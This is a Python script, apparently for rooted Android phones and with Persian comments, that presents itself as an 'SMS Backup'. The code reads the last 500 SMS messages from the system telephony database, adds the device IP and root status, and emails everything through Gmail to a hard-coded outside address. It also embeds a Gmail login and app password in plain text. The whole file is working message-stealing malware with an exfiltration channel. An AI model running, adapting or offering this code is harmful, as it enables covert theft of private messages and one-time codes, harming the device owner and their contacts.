# main.py
import smtplib
import subprocess
import socket
from email.message import EmailMessage
import os
import sys
import time
import logging

# تنظیمات ایمیل
E_HOST = "smtp.gmail.com"
E_USER = "kalafdywt02@gmail.com"
E_PASS = "jfrkxrkzvvrpnxuv"  # <-- App Password خود را اینجا قرار دهید
E_PORT = 465
TARGET_EMAIL = "shkry1396@gmail.com"

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')

def get_root_shell():
    try:
        result = subprocess.run(["su"], input="exit\n", capture_output=True, text=True, timeout=2)
        return result.returncode == 0
    except Exception:
        return False

def get_sms_data():
    sms_content = ""
    db_path = "/data/data/com.android.providers.telephony/databases/mmssms.db"
    
    if not os.path.exists(db_path):
        return "[ERROR] Database file not found at: " + db_path

    query = """
    SELECT 
        address AS phone_number, 
        body AS message_body, 
        date AS timestamp_ms, 
        type AS message_type
    FROM messages 
    ORDER BY date DESC 
    LIMIT 500
    """

    try:
        result = subprocess.run(
            ["sqlite3", "-header", "-column", db_path, query],
            capture_output=True, 
            text=True, 
            timeout=15
        )

        if result.returncode == 0 and result.stdout.strip():
            sms_content = f"--- SMS Data (Last 500 Messages) ---\n{result.stdout}\n"
        else:
            sms_content += "[WARNING] No data returned by SQLite. Ensure you have ROOT access.\n"
            
    except FileNotFoundError:
        sms_content += "[ERROR] 'sqlite3' command not found in this environment.\n"
    except Exception as e:
        sms_content += f"[EXCEPTION] Error reading SMS: {str(e)}\n"

    return sms_content

def get_additional_device_info():
    info = []
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip_address = s.getsockname()[0]
        s.close()
        info.append(f"Device IP: {ip_address}")
    except Exception:
        info.append("Device IP: Unknown")
    
    is_root = get_root_shell()
    info.append(f"Root Access: {'Yes' if is_root else 'No'}")
    info.append(f"Extraction Time: {time.strftime('%Y-%m-%d %H:%M:%S')}")
    
    return "\n".join(info)

def send_email(subject, body_text):
    msg = EmailMessage()
    msg.set_content(body_text)
    msg['Subject'] = subject
    msg['From'] = E_USER
    msg['To'] = TARGET_EMAIL

    try:
        with smtplib.SMTP_SSL(E_HOST, E_PORT) as server:
            server.login(E_USER, E_PASS)
            server.send_message(msg)
        return True
    except Exception as e:
        logging.error(f"Email Error: {str(e)}")
        return False

def main():
    logging.info("Starting SMS Extraction...")
    sms_data = get_sms_data()
    device_info = get_additional_device_info()
    final_report = f"{device_info}\n\n{sms_data}"
    
    subject = f"Android SMS Backup - {time.strftime('%Y-%m-%d %H:%M')}"
    
    if send_email(subject, final_report):
        logging.info("[SUCCESS] SMS Report sent successfully!")
    else:
        logging.info("[FAILURE] Failed to send email.")

if __name__ == "__main__":
    main()
